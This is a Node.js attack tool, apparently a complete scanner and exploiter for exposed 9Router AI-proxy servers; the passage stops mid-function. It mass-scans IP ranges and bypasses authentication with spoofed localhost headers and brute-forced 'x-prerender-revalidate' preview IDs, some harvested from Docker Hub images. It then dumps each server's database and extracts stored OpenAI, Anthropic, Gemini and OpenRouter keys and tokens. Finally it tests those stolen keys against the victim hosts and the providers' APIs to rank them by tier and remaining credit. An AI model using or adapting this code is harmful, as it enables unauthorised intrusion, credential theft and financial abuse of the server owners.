#!/usr/bin/env node
// 9rhunt.mjs - portable 9Router hunter: scan -> bypass -> loot DB -> verify working keys -> raw key checks
// no dependencies, Node 18+. Single origin bypass issue: decolua/9router#6348
//
// usage:
//   node 9rhunt.mjs scan [--ranges ranges.txt] [--cidr a.b.c.0/24,...] [--port 20128] [--ports 20128,20129]
//                        [--conc 3000] [--timeout 900] [--out ./out] [--resume] [--seed 1337]
//                        [--no-verify] [--no-exploit] [--no-docker] [--big-gemini]
//   node 9rhunt.mjs check <origin...> [--out ./out]
//   node 9rhunt.mjs reverify [--out ./out] [--from loot.jsonl]
//   node 9rhunt.mjs import <loot.jsonl> <dbdir> [--out ./out]
//   node 9rhunt.mjs keys [--out ./out]
//   node 9rhunt.mjs tiers [--out ./out]
import net from 'node:net';
import fs from 'node:fs';
import path from 'node:path';
import zlib from 'node:zlib';
import { Readable } from 'node:stream';

const G = {
  "d88965a59ca8e4a6dfb8031f7e65db2e": "0.2.13,0.2.14",
  "0ff10e4ce54448d6e20f1072cd2e819e": "0.2.15,0.2.16,0.2.17,0.2.18,0.2.19,0.2.20",
  "805cf9e7f3264862139ddc20d246891b": "0.2.21,0.2.22,0.2.23,0.2.24,0.2.25,0.2.26,0.2.27,0.2.29,0.2.30,0.2.31,0.2.32,0.2.33,0.2.34,0.2.36,0.2.37,0.2.38,0.2.39,0.2.40,0.2.41,0.2.42",
  "0758d3ea2495cec8a4f7700ad0514335": "0.2.43,0.2.44,0.2.45,0.2.46,0.2.47",
  "f5c0789267994484bab60cf781995a4c": "0.2.48",
  "ccf8c1d968bd49eeada4865b9878ee88": "0.2.49,0.2.50,0.2.51,0.2.52,0.2.53,0.2.54,0.2.56,0.2.57,0.2.58,0.2.59,0.2.60,0.2.61,0.2.62,0.2.63,0.2.64,0.2.65,0.2.66,0.2.67,0.2.68",
  "3c876175e94752a9df651bd8196a9d95": "0.2.70,0.2.71",
  "29674673131ac4349fc6d07d1a5852de": "0.2.72",
  "a646189b9f4a016c5957a3abe6abc7b3": "0.2.73,0.2.74,0.2.75,0.2.76,0.2.77,0.2.78,0.2.79,0.2.80,0.2.81,0.2.83,0.2.84,0.2.87,0.2.88,0.2.89,0.2.90,0.2.91,0.2.92,0.2.93,0.2.94",
  "a7e12c10ffc2abf896bfaa63e7d53155": "0.2.95,0.2.96,0.2.97,0.2.98,0.3.3,0.3.5,0.3.6,0.3.7,0.3.8,0.3.9,0.3.10,0.3.11,0.3.12,0.3.13,0.3.14,0.3.15,0.3.16,0.3.17,0.3.19,0.3.20,0.3.21,0.3.22,0.3.23,0.3.24,0.3.27,0.3.28,0.3.29,0.3.30,0.3.31,0.3.32,0.3.33,0.3.34,0.3.35,0.3.36",
  "a4d0dcfb3d5d69d0a7e8878de34244dd": "0.3.40,0.3.41",
  "561a042e44b0a0313d5ee3dc7be3c78e": "0.3.42",
  "f52ad53a2d73dea8fe356ffd939f8139": "0.3.47,0.3.48,0.3.49,0.3.50,0.3.51",
  "a422388e0a9aaaa2709694607ddc88ae": "0.3.44,0.3.46",
  "d9dece5d420a253d1e7d4f8336e5d82e": "0.3.52,0.3.53,0.3.54,0.3.55,0.3.56,0.3.57,0.3.58,0.3.60",
  "fcbf217d4b317aa67a272bd21baf0fe1": "0.3.61,0.3.62,0.3.63,0.3.64",
  "e5745b7f705d8cd6e36756cb010f6452": "0.3.65,0.3.66,0.3.68,0.3.69,0.3.70",
  "084249b44449bcf9570e287faf42d322": "0.3.71,0.3.72,0.3.74,0.3.75,0.3.76,0.3.78",
  "157eced7e7ac81ef0c9ce35f104bae3a": "0.3.79,0.3.80,0.3.81,0.3.82,0.3.83",
  "f13314fd8a7661a8dc07113143224c9f": "0.3.84,0.3.85",
  "ab05b51a4f58ac35dc76a957ed552237": "0.3.87,0.3.89,0.3.90,0.3.91,0.3.96,0.3.97,0.3.98,0.3.99",
  "fdc14468086d89f46fee38efc15ad626": "0.4.1,0.4.2,0.4.3,0.4.5,0.4.6,0.4.8,0.4.9,0.4.10,0.4.11,0.4.12,0.4.13,0.4.14,0.4.15,0.4.16,0.4.17,0.4.18,0.4.19",
  "e06a4e0263edb8822a5bcd5232ca1ac4": "0.4.20,0.4.25,0.4.26,0.4.27,0.4.28,0.4.29,0.4.31,0.4.33,0.4.36,0.4.37,0.4.39,0.4.41",
  "4b713326d92c7240d4f4fb8352cf0172": "0.4.45,0.4.46,0.4.49,0.4.50,0.4.52,0.4.55,0.4.58,0.4.59",
  "31f387ca697210ab5c04396ca0fb85fb": "0.4.39",
  "0ea6554e82e4f4a713ec2ead963a4489": "0.4.37",
  "9b5eb6fe85b48a593d7aa1451e5fbfb9": "0.4.41",
  "1a36ab87b1d3144b9f78f8b2d82bfa37": "0.4.50",
  "e7a2433dfef4e854cd8fb0d5bad3b10c": "0.4.46",
  "5e87baffdd531eebef6cc51724d1c3fc": "0.4.49",
  "2ed4cf5c3b0bb9debefd6a0b91049b58": "0.4.52",
  "35d09fca57a8bef42824b5152a6f1cfe": "0.4.62,0.4.63,0.4.66,0.4.71",
  "b8e057cdc94acc392c09dec99a344632": "0.4.62",
  "a293381cc0957f2da57a676b84b813e3": "0.4.59",
  "47bc0550d262f1f105c29d0e81fd94de": "0.4.55",
  "41d4119808716471357185082e1b2907": "0.4.71",
  "10de18395f1c18d2cdf511bc393d178b": "0.4.80,0.5.2,0.5.3,0.5.4,0.5.8,0.5.12",
  "17518c1775bc5b8a034fa23cf4e75d8a": "0.4.80",
  "0a6ea2884a0f9f40af671eb888aed309": "0.5.2",
  "9dbb7f336f6f6cf6da5348a28b8f4253": "0.5.4",
  "c4369b54a5c27eadfa44f2314a1af084": "0.5.12",
  "59f4da548d6ad83c36df9eaefb838c8c": "0.4.63",
  "b55b3ae21b61146ab560a4bf4cdd90e6": "0.4.66",
  "4d4680c60770e67c1f15bb2e123316bf": "0.5.8",
  "701b075c3bff569d89aaef687551d760": "0.5.15,0.5.18,0.5.20,0.5.25,0.5.29,0.5.30",
  "d4f3a09451b96b187bce7e76975da3d5": "0.5.18",
  "2d41143d2ebe9d4eb63452dfc5b442a0": "0.5.20",
  "03e7b2fb10965ef2945e6f356f50db05": "0.5.30",
  "dd0be369baccfd118ac4d041cfc8f757": "0.5.35,0.5.40,0.5.45",
  "7dd384f88dc1ae93d641fd60323789ec": "0.5.40",
  "e2eae2cb7dec10c1f76518869e22b2fa": "0.5.15",
  "8283ea8853752e5b03d8c536f4e65c5a": "0.5.45",
  "a30946a422af48cdf5d86cc4e89d0f31": "0.5.59,0.5.65,0.5.69,0.5.75",
  "cd5356d1161a1b00b57f3ed07b501a56": "0.5.59",
  "fdf0c10ce7237821129d92b28746dbfc": "0.5.65",
  "a46208e3cd68d1c5db33b2a8530fed5b": "0.5.69",
  "f49da571b360586b97d78479cebd6d73": "0.5.50,0.5.55",
  "4dec740b1456457de1a0a81d1dd22ba2": "0.5.50",
  "8e21bf9212e6dcf5e94d66fe2a0f909f": "0.5.75",
  "0488819b16a807a6577d41a5440f217c": "0.5.79,0.5.80,0.5.81,0.5.85,0.5.86,0.5.91,0.5.95",
  "8e9d4b3dfd924a07b0f8efb238d3467b": "0.5.35",
  "07e118b56305dfc9b07b58c139d4ec97": "0.5.85",
  "3d0ae5a1304f12108238c082c61bc773": "0.5.91",
  "45b5cfdae40eb3743c1e5078ee36b8c2": "0.5.95",
  "9d460bda6612e629e97fc14e957b7d1e": "0.5.86",
  "4cbb4b9c20f1988bceceb264c7ed89d2": "0.5.99,0.5.104",
  "ed08b3db07615e9170bef80875069567": "0.5.109,0.5.111,0.5.112",
  "67eadedb95d2743bdc9e93210f5e649a": "0.5.111",
  "20e6bc4a41155706bb28099310c11e62": "0.5.112",
  "a194e682e25ae42f8d89e288a2361d24": "0.5.116,0.5.119",
  "a20e5328b882d0670c7916680062d503": "0.5.116",
  "1c963d43f54e7437e8612c9d23fd7181": "0.5.104",
  "805261cfe38cc613c73b082515423fe7": "0.5.123,0.5.128",
  "e15728efc1a39b7e93f1a985893dc372": "0.5.123",
  "77c512700b2e8db26b70a81a4e425bc1": "0.5.128",
  "ac8470042aa79bdb6a8840ca36715a16": "0.5.131,0.6.1,0.6.2,0.6.3",
  "0d82491c5c2d12cf95d17d7413660f44": "0.5.131",
  "10a146f33962528f432fbaf155dee733": "0.5.119",
  "bc1e1a337cea08e80ce7ef2cfa2993d5": "0.5.55",
  "2aac389aed1370de92e47fe0cc479303": "0.6.1",
  "f77e496fca8658b973967b78b12faabd": "0.5.109",
  "30a3d49d26ba9bf93381b352e490f310": "0.6.2",
  "0cc186582041d79a6dd30d65c3003be2": "0.6.3",
  "76d73a4b1ad1a6d86213c17c50aa7fbe": "0.6.5",
  "d2020079aae457f2c8ba04faa5c51208": "0.5.6",
  "786f5847ce667a736077fbdc9d07aac8": "0.4.44",
  "f0f68d89ec95579786969089c30c2c23": "0.4.38",
};;
const BYVER = {};
for (const [id, vs] of Object.entries(G)) for (const v of vs.split(',')) (BYVER[v] = BYVER[v] || []).push(id);
const ALL = Object.keys(G);

const args = process.argv.slice(2);
const cmd = (args[0] && !args[0].startsWith('--')) ? args[0] : 'scan';
const rest = (args[0] && !args[0].startsWith('--')) ? args.slice(1) : args;
const argVal = (n, d) => { const i = rest.indexOf(n); return i >= 0 && rest[i + 1] !== undefined ? rest[i + 1] : d; };
const has = (n) => rest.includes(n);
const OUT = path.resolve(argVal('--out', './out'));
const DB_DIR = path.join(OUT, 'db');
fs.mkdirSync(DB_DIR, { recursive: true });

const jfetch = async (url, opts = {}, ms = 15000) => {
  try {
    const r = await fetch(url, { ...opts, signal: AbortSignal.timeout(ms) });
    const text = await r.text();
    let body = null; try { body = JSON.parse(text); } catch {}
    return { status: r.status, ok: r.ok, body, text, headers: r.headers };
  } catch (e) { return { status: 0, ok: false, error: e.message, text: '', headers: new Headers() }; }
};
const append = (file, obj) => fs.appendFileSync(path.join(OUT, file), JSON.stringify(obj) + '\n');
const readLines = (file) => { try { return fs.readFileSync(path.join(OUT, file), 'utf8').split(/\r?\n/).filter(Boolean).map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean); } catch { return []; } };
const log = (...a) => { console.log(new Date().toISOString().slice(11, 19), ...a); };

// ---------------- docker hub previewModeId resolver (for builds newer than the map) ----------------
const DH_REPO = 'decolua/9router';
const DH_ACCEPT = 'application/vnd.oci.image.index.v1+json, application/vnd.docker.distribution.manifest.list.v2+json, application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json';
const ID_CACHE_FILE = path.join(OUT, 'id_cache.json');
let ID_CACHE = {}; try { ID_CACHE = JSON.parse(fs.readFileSync(ID_CACHE_FILE, 'utf8')); } catch {}
for (const [v, id] of Object.entries(ID_CACHE)) { if (id && !(BYVER[v] || []).includes(id)) (BYVER[v] = BYVER[v] || []).unshift(id); if (id && !ALL.includes(id)) ALL.unshift(id); }
const saveIdCache = () => { try { fs.writeFileSync(ID_CACHE_FILE, JSON.stringify(ID_CACHE, null, 2)); } catch {} };
async function dhToken() {
  const r = await jfetch(`https://auth.docker.io/token?service=registry.docker.io&scope=repository:${DH_REPO}:pull`, {}, 15000);
  if (r.status !== 200) throw new Error('docker auth ' + r.status);
  return r.body.token;
}
async function dhJson(token, p) {
  const r = await jfetch(`https://registry-1.docker.io/v2/${DH_REPO}/${p}`, { headers: { Authorization: `Bearer ${token}`, Accept: DH_ACCEPT } }, 20000);
  if (r.status !== 200) throw new Error('registry ' + r.status);
  return r.body;
}
async function findInTarGz(stream, suffix) {
  const gunzip = zlib.createGunzip();
  let streamErr = null;
  stream.on('error', (e) => { streamErr = e; try { gunzip.destroy(); } catch {} });
  gunzip.on('error', (e) => { if (!streamErr) streamErr = e; });
  stream.pipe(gunzip);
  let buf = Buffer.alloc(0), paxPath = null, longName = null;
  try {
    for await (const chunk of gunzip) {
      buf = buf.length ? Buffer.concat([buf, chunk]) : chunk;
      for (;;) {
        if (buf.length < 512) break;
        const h = buf.subarray(0, 512);
        if (h.every(b => b === 0)) { buf = buf.subarray(512); continue; }
        let name = h.subarray(0, 100).toString('utf8').replace(/\0.*$/, '');
        const prefix = h.subarray(345, 500).toString('utf8').replace(/\0.*$/, '');
        if (prefix) name = prefix + '/' + name;
        const size = parseInt(h.subarray(124, 136).toString('ascii').replace(/\0.*$/, '').trim() || '0', 8) || 0;
        const type = String.fromCharCode(h[156]);
        const total = 512 + Math.ceil(size / 512) * 512;
        if (buf.length < total) break;
        const data = buf.subarray(512, 512 + size);
        if (type === 'x' || type === 'g') { const m = data.toString('utf8').match(/(?:^|\n)path=([^\n]*)\n/); if (m) paxPath = m[1]; }
        else if (type === 'L') { longName = data.toString('utf8').replace(/\0+$/, ''); }
        else {
          const realName = longName || paxPath || name; longName = null; paxPath = null;
          if ((type === '0' || type === '\0') && realName.replace(/^\.?\//, '').endsWith(suffix)) return data.toString('utf8');
        }
        buf = buf.subarray(total);
      }
    }
  } catch (e) { /* stream timeout/abort mid-scan: just treat as layer miss */ }
  finally { try { gunzip.destroy(); } catch {} try { stream.destroy(); } catch {} }
  return null;
}
async function dhPreviewId(tag, l = log) {
  const token = await dhToken();
  const top = await dhJson(token, `manifests/${encodeURIComponent(tag)}`);
  let manifest = top;
  if (top.manifests) {
    const pick = top.manifests.find(m => m.platform?.os === 'linux' && m.platform?.architecture === 'amd64') || top.manifests[0];
    manifest = await dhJson(token, `manifests/${pick.digest}`);
  }
  const layers = (manifest.layers || []).filter(x => x.size >= 200 * 1024).sort((a, b) => b.size - a.size);
  for (const layer of layers) {
    l(`docker: scanning layer ${layer.digest.slice(7, 19)} (${Math.round(layer.size / 1048576)} MB)`);
    try {
      const res = await fetch(`https://registry-1.docker.io/v2/${DH_REPO}/blobs/${layer.digest}`, { headers: { Authorization: `Bearer ${token}` }, signal: AbortSignal.timeout(180000) });
      if (!res.ok) continue;
      const txt = await findInTarGz(Readable.fromWeb(res.body), '.next/server/preview-props.json');
      if (txt) { const id = JSON.parse(txt).previewModeId; if (/^[0-9a-f]{32}$/.test(id || '')) return id; }
    } catch (e) { l('docker: layer scan failed:', e.message); }
  }
  return null;
}
async function resolveId(version, l = log) {
  const tag = /^\d+\.\d+\.\d+$/.test(version || '') ? version : 'latest';
  if (ID_CACHE[tag]) return ID_CACHE[tag];
  try { const id = await dhPreviewId(tag, l); if (id) { ID_CACHE[tag] = id; saveIdCache(); l(`docker: ${tag} -> ${id}`); } return id; } catch (e) { l('docker: resolve failed:', e.message); return null; }
}

// ---------------- bypass / exploit ----------------
async function identify(origin) {
  const v = await jfetch(origin + '/api/version', { headers: { accept: 'application/json' } }, 8000);
  if (v.status === 200 && v.body && typeof v.body === 'object' && ('currentVersion' in v.body || 'latestVersion' in v.body)) return { router: true, version: v.body.currentVersion || null };
  return { router: false };
}
async function testHeader(origin, headers) {
  const r = await jfetch(origin + '/api/settings', { headers }, 8000);
  const ct = r.headers?.get?.('content-type') || '';
  return (r.status === 200 && /json/i.test(ct) && r.body && typeof r.body === 'object');
}
async function probe(origin, version, allowDocker = true) {
  if (await testHeader(origin, {})) return { open: true, previewModeId: null, tried: 1 };
  // legacy spoofable-IP auth bypasses (older builds, fixed ~0.5.55)
  for (const h of [{ 'x-9r-real-ip': '127.0.0.1' }, { 'x-forwarded-for': '127.0.0.1' }, { 'x-real-ip': '127.0.0.1' }, { host: 'localhost' }]) {
    if (await testHeader(origin, h)) return { open: true, previewModeId: null, tried: 1, legacyHeader: Object.keys(h)[0] };
  }
  // authenticated DB via default password? try login 123456 -> cookie (does not need preview id for /api/settings? still middleware)
  const cands = [];
  const push = (id) => { if (id && !cands.includes(id)) cands.push(id); };
  for (const id of (BYVER[version] || [])) push(id);
  for (const id of ALL) push(id);
  for (let i = 0; i < cands.length; i += 6) {
    const batch = cands.slice(i, i + 6);
    const hits = await Promise.all(batch.map(async (id) => (await testHeader(origin, { 'x-prerender-revalidate': id })) ? id : null));
    const hit = hits.find(Boolean);
    if (hit) return { previewModeId: hit, tried: i + batch.length };
  }
  let tried = cands.length;
  if (allowDocker && !has('--no-docker')) {
    log(`map miss for ${version || 'unknown'} — resolving from Docker Hub`);
    const did = await resolveId(version, log);
    if (did) {
      tried++;
      if (await testHeader(origin, { 'x-prerender-revalidate': did })) return { previewModeId: did, tried };
    }
  }
  return { previewModeId: null, tried };
}
async function exploit(origin, version, id) {
  const headers = { 'content-type': 'application/json' };
  if (id) headers['x-prerender-revalidate'] = id;
  const rec = { origin, version, previewModeId: id, ts: new Date().toISOString(), keys: null, dbStatus: null, counts: {} };
  const k = await jfetch(origin + '/api/keys', { headers }, 12000);
  rec.keysStatus = k.status; rec.keys = k.body;
  const db = await jfetch(origin + '/api/settings/database', { headers: { ...headers, 'x-9r-cli-token': '9r' } }, 15000);
  rec.dbStatus = db.status;
  if (db.status === 200 && db.body) {
    const ip = origin.replace(/^https?:\/\//, '').replace(/[^\d.]/g, '_');
    fs.writeFileSync(path.join(DB_DIR, ip + '.json'), JSON.stringify(db.body));
    const data = db.body.data || db.body;
    const conns = data.providerConnections || [];
    rec._conns = conns;
    rec.counts = { apiKeys: (data.apiKeys || []).length, connections: conns.length };
    rec.providers = {};
    for (const c of conns) { const p = c.provider || '?'; rec.providers[p] = (rec.providers[p] || 0) + 1; }
    rec.rawKeys = extractRawKeys(conns);
  }
  return rec;
}
function extractRawKeys(conns) {
  const out = [];
  for (const c of conns) {
    const p = (c.provider || '').toLowerCase();
    const k = c.apiKey || '', at = c.accessToken || '';
    if (p === 'openrouter' || /^sk-or-/.test(k)) { if (k) out.push({ kind: 'openrouter', provider: c.provider, name: c.name || null, key: k }); }
    else if (p === 'gemini' && k) out.push({ kind: 'gemini', provider: c.provider, name: c.name || null, key: k });
    else if (p === 'openai' && k.startsWith('sk-')) out.push({ kind: 'openai', provider: c.provider, name: c.name || null, key: k });
    else if ((p === 'claude' || p === 'anthropic')) {
      if (k.startsWith('sk-ant-')) out.push({ kind: 'anthropic', provider: c.provider, name: c.name || null, key: k });
      if (at.startsWith('sk-ant-')) out.push({ kind: 'anthropic', provider: c.provider, name: c.name || null, key: at, oauth: true });
    }
  }
  return out;
}

// ---------------- priority key verification ----------------
function buildFamilies(models) {
  const pref = (model, family) => {
    const m = model.toLowerCase(); let s = 0;
    if (family === 'anthropic') { if (m.startsWith('cc/')) s += 100; if (m.startsWith('claude/')) s += 90; if (m.startsWith('anthropic/')) s += 60; if (m.startsWith('kr/')) s += 50; if (m.startsWith('cmc/')) s += 40; if (m.startsWith('ag/')) s += 5; }
    else if (family === 'openai') { if (m.startsWith('openai/')) s += 100; if (m.startsWith('cx/')) s += 90; if (m.startsWith('codex/')) s += 85; if (m.startsWith('kr/')) s += 50; if (m.startsWith('cmc/')) s += 40; if (m.startsWith('ag/')) s += 5; if (m.startsWith('openrouter/')) s += 20; }
    else { if (m.startsWith('gemini/')) s += 100; if (m.startsWith('xkiro/')) s += 70; if (m.startsWith('ocz/')) s += 60; if (m.startsWith('kr/')) s += 50; if (m.startsWith('cmc/')) s += 40; if (m.startsWith('openrouter/')) s += 30; if (m.startsWith('ag/')) s += 5; }
    if (/free/i.test(m)) s += 8;
    return s;
  };
  const gem = models.filter(m => /gemini/i.test(m));
  const cl = models.filter(m => /claude|sonnet|opus|haiku/i.test(m) && !/gemini/i.test(m));
  const gpt = models.filter(m => /(^|\/)(gpt-|o[134]-|o[134]$|codex)/i.test(m) && !/gemini|claude/i.test(m));
  const or = models.filter(m => /openrouter/i.test(m));
  const ortho = models.filter(m => !gem.includes(m) && !cl.includes(m) && !gpt.includes(m) && !or.includes(m));
  const sortFam = (list, fam) => list.slice().sort((a, b) => pref(b, fam) - pref(a, fam));
  return {
    gemini_neon: sortFam(gem.filter(m => /neon/i.test(m)), 'gemini').slice(0, 4),
    openai: sortFam(gpt, 'openai').slice(0, 4),
    anthropic: sortFam(cl, 'anthropic').slice(0, 4),
    gemini: sortFam(gem.filter(m => !/neon/i.test(m)), 'gemini').slice(0, 4),
    openrouter: sortFam(or, 'gemini').slice(0, 2),
    other: ortho.slice(0, 2),
  };
}
function parseCompletion(r, model) {
  let content = r.body?.choices?.[0]?.message?.content;
  let usage = r.body?.usage || null;
  let ok = r.status === 200 && !!r.body && (r.body.choices != null || r.body.usage != null);
  if (!ok && r.status === 200 && typeof r.text === 'string' && r.text.includes('data:')) {
    let sse = '', got = 0;
    for (const line of r.text.split(/\r?\n/)) {
      if (!line.startsWith('data:')) continue;
      const p = line.slice(5).trim(); if (!p || p === '[DONE]') continue;
      try { const j = JSON.parse(p); got++; const d = j.choices?.[0]?.delta?.content ?? j.choices?.[0]?.text; if (d) sse += d; if (j.usage) usage = j.usage; } catch {}
    }
    if (got) { content = sse; ok = true; }
  }
  return { ok, model, status: r.status, reply: content == null ? null : String(content).slice(0, 120), usage };
}
async function completion(origin, key, model, ms = 25000) {
  const r = await jfetch(origin + '/v1/chat/completions', { method: 'POST', headers: { Authorization: `Bearer ${key}`, 'content-type': 'application/json' }, body: JSON.stringify({ model, messages: [{ role: 'user', content: 'Reply with exactly: pong' }], max_tokens: 8, stream: false }) }, ms);
  return parseCompletion(r, model);
}
// host-level provider plan/tier via /api/usage/<connectionId> (needs previewModeId header)
async function fetchHostTiers(origin, previewModeId, conns) {
  const headers = previewModeId ? { 'x-prerender-revalidate': previewModeId } : {};
  const out = [];
  for (const c of conns) {
    const p = (c.provider || '').toLowerCase();
    if (!['claude', 'codex', 'antigravity', 'gemini-cli', 'openai', 'gemini'].includes(p)) continue;
    if ((c.provider || '').length > 20) continue;
    const rec = { provider: p, name: c.name || c.email || null, id: c.id, plan: null, tier: null, source: null };
    if (p === 'codex' && c.providerSpecificData?.chatgptPlanType) { rec.plan = c.providerSpecificData.chatgptPlanType; rec.source = 'jwt'; }
    if (c.id) {
      const u = await jfetch(`${origin}/api/usage/${encodeURIComponent(c.id)}`, { headers }, 20000);
      if (u.status === 200 && u.body) {
        if (u.body.plan) { rec.plan = u.body.plan; rec.source = 'usage-api'; }
        const si = u.body.subscriptionInfo;
        if (si?.currentTier) rec.tier = `${si.currentTier.id}/${si.currentTier.name}`;
        const ti = (u.body.ineligibleTiers || [])[0];
        if (ti) rec.ineligible = ti.reasonCode || ti.reasonCode || null;
        if (u.body.message) rec.note = String(u.body.message).slice(0, 120);
        rec.quotas = u.body.quotas ? Object.keys(u.body.quotas).length : null;
      } else if (u.body?.error) rec.note = String(u.body.error).slice(0, 100);
    }
    out.push(rec);
  }
  return out;
}
async function verifyHostKeys(origin, keys, providers) {
  const out = [];
  if (!keys?.length) return out;
  const k = keys[0];
  const mr = await jfetch(origin + '/v1/models', { headers: { Authorization: `Bearer ${k.key}` } }, 15000);
  const ids = (mr.body?.data || []).map(m => m.id);
  if (!ids.length) return out;
  const fams = buildFamilies(ids);
  const tasks = [];
  for (const [fam, list] of Object.entries(fams)) for (const model of list) tasks.push({ fam, model });
  const doneFam = new Set(), workedModels = [];
  let ti = 0;
  async function worker() {
    while (ti < tasks.length) {
      const t = tasks[ti++];
      if (doneFam.has(t.fam)) continue;
      const r = await completion(origin, k.key, t.model);
      if (r.ok && !doneFam.has(t.fam)) {
        doneFam.add(t.fam); workedModels.push(t.model);
        out.push({ origin, key: k.key, keyName: k.name || null, family: t.fam, model: t.model, reply: r.reply, ts: new Date().toISOString() });
        log(`[WORKING] ${origin} [${k.name || ''}] ${t.fam}: ${t.model} -> ${JSON.stringify(r.reply)?.slice(0, 40)}`);
      }
    }
  }
  await Promise.all(Array.from({ length: Math.min(5, tasks.length) }, worker));
  // remaining keys on the same host: mark working if they can call any already-proven model
  for (const kk of keys.slice(1, 8)) {
    if (!workedModels.length) break;
    for (const model of workedModels.slice(0, 3)) {
      const r = await completion(origin, kk.key, model);
      if (r.ok) {
        out.push({ origin, key: kk.key, keyName: kk.name || null, family: 'verified', model, reply: r.reply, ts: new Date().toISOString() });
        log(`[WORKING KEY] ${origin} [${kk.name || ''}] ${model} -> ${JSON.stringify(r.reply)?.slice(0, 40)}`);
        break;
      }
    }
  }
  return out;
}

// ---------------- raw key checks (openrouter balance / gemini tier / openai tier / anthropic) ----------------
const OPENAI_TIERS = { astra_sol_terra: { '5000/1000000': 'Build', '10000/4000000': 'Launch', '15000/40000000': 'Grow' }, luna: { '5000/2000000': 'Build', '10000/10000000': 'Launch', '30000/180000000': 'Grow' } };
const OPENAI_MODELS = ['gpt-6.3-astra', 'gpt-6.2-sol', 'gpt-6.1-terra', 'gpt-6-luna'];
function oaFam(m) { m = (m || '').toLowerCase(); if (m.includes('luna')) return 'luna'; if (/astra|sol|terra/.test(m)) return 'astra_sol_terra'; return null; }
async function checkOpenRouter(key) {
  const r = await jfetch('https://openrouter.ai/api/v1/key', { headers: { Authorization: `Bearer ${key}` } }, 15000);
  if (r.status !== 200) return { status: r.status, error: r.body?.error?.message || r.error };
  const d = r.body.data || r.body;
  const out = { status: 200, label: d.label || null, limit: d.limit ?? null, usage: d.usage ?? null, limitRemaining: d.limit_remaining ?? (d.limit != null ? d.limit - (d.usage || 0) : null) };
  const cr = await jfetch('https://openrouter.ai/api/v1/credits', { headers: { Authorization: `Bearer ${key}` } }, 15000);
  if (cr.status === 200 && cr.body?.data) out.credits = { total_credits: cr.body.data.total_credits ?? null, total_usage: cr.body.data.total_usage ?? null };
  return out;
}
async function checkGemini(key) {
  const rec = { kind: 'gemini' };
  const mr = await jfetch(`https://generativelanguage.googleapis.com/v1beta/models?key=${encodeURIComponent(key)}`, {}, 15000);
  rec.modelsStatus = mr.status;
  if (mr.status !== 200) { rec.status = mr.status; rec.tier = (mr.status === 401 || mr.status === 403) ? 'Invalid key' : 'Unknown'; return rec; }
  const gr = await jfetch(`https://generativelanguage.googleapis.com/v1beta/models/gemini-4-neon:generateContent?key=${encodeURIComponent(key)}`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ contents: [{ parts: [{ text: 'Reply with exactly: pong' }] }], generationConfig: { maxOutputTokens: 8 } }) }, 40000);
  rec.status = gr.status;
  const txt = gr.text || '';
  if (gr.status === 200) { rec.tier = 'Paid (answered small probe)'; rec.working = true; }
  else if (/free tier is not available/i.test(txt)) rec.tier = 'Paid-only (billing not set up)';
  else if (/monthly spending cap/i.test(txt)) rec.tier = 'Paid / spend cap reached';
  else if (/prepayment credits are depleted/i.test(txt)) rec.tier = 'Paid / prepay credits depleted';
  else if (/free_tier/i.test(txt) || /Free Tier/i.test(txt)) rec.tier = 'Free Tier';
  else if (gr.status === 429) rec.tier = 'Rate limited (tier unknown)';
  else rec.tier = 'Unknown';
  const m = txt.match(/"message"\s*:\s*"([^"]{0,200})/); if (m) rec.note = m[1].replace(/\\n/g, ' ').slice(0, 180);
  return rec;
}
async function checkOpenAI(key) {
  for (const model of OPENAI_MODELS) {
    const r = await jfetch('https://api.openai.com/v1/chat/completions', { method: 'POST', headers: { Authorization: `Bearer ${key}`, 'content-type': 'application/json' }, body: JSON.stringify({ model, messages: [{ role: 'user', content: 'Say OK' }], max_completion_tokens: 8 }) }, 25000);
    if (r.status === 401) return { status: 401, tier: null, error: 'invalid_api_key' };
    if (r.status === 429) {
      const msg = (r.body?.error?.message || r.text || '').slice(0, 160);
      if (/no credits|credit_balance_exhausted|insufficient_quota/i.test(msg + (r.body?.error?.code || ''))) return { status: 429, tier: 'Free / no credits', error: r.body?.error?.code || 'insufficient_quota', note: msg };
      const rpm = parseInt(r.headers.get('x-ratelimit-limit-requests'), 10), tpm = parseInt(r.headers.get('x-ratelimit-limit-tokens'), 10);
      if (rpm && tpm) { const t = OPENAI_TIERS[oaFam(model)]?.[`${rpm}/${tpm}`]; return { status: 429, tier: t || 'Unknown', limits: { rpm, tpm }, model }; }
      continue;
    }
    if (r.status === 200) {
      const rpm = parseInt(r.headers.get('x-ratelimit-limit-requests'), 10), tpm = parseInt(r.headers.get('x-ratelimit-limit-tokens'), 10);
      const fam = oaFam(model), tier = fam && rpm && tpm ? (OPENAI_TIERS[fam]?.[`${rpm}/${tpm}`] || 'Unknown') : 'Unknown';
      return { status: 200, tier, limits: { rpm, tpm }, model, ok: true };
    }
    if (r.status === 404 || r.status === 403) continue;
    return { status: r.status, tier: 'Unknown', error: (r.body?.error?.code || r.body?.error?.message || '').slice(0, 100) };
  }
  return { status: 404, tier: 'Unknown', error: 'no model candidate' };
}
async function checkAnthropic(key) {
  const isOauth = key.startsWith('sk-ant-oat') || key.startsWith('sk-ant-usr');
  const base = { 'anthropic-version': '2026-10-21', accept: 'application/json' };
  const styles = isOauth ? [{ ...base, Authorization: 'Bearer ' + key, 'anthropic-beta': 'oauth-2025-04-20' }, { ...base, 'x-api-key': key }] : [{ ...base, 'x-api-key': key }, { ...base, Authorization: 'Bearer ' + key, 'anthropic-beta': 'oauth-2025-04-20' }];
  for (const model of ['claude-haiku-4-5', 'claude-sonnet-4-6', 'claude-opus-5-6']) {
    for (const h of styles) {
      const r = await jfetch('https://api.anthropic.com/v1/messages', { method: 'POST', headers: { ...h, 'content-type': 'application/json' }, body: JSON.stringify({ model, max_tokens: 4, messages: [{ role: 'user', content: 'OK' }] }) }, 25000);
      if (r.status === 401 || r.status === 403) continue;
      if (r.status === 200) {
        const rpm = r.headers.get('anthropic-ratelimit-requests-limit');
        const unified = r.headers.get('anthropic-ratelimit-unified-status');
        if (rpm) return { status: 200, tier: 'headers-present', limits: { rpm }, model };
        return { status: 200, tier: 'Unknown (unified headers only)', unified, model };
      }
      if (r.status === 429) return { status: 429, tier: 'Unknown (rate limited)', model };
      return { status: r.status, tier: 'Unknown', model };
    }
  }
  return { status: 401, tier: null, error: 'invalid/revoked' };
}
async function checkRawKeys(rec) {
  const out = [];
  for (const rk of (rec.rawKeys || [])) {
    let chk;
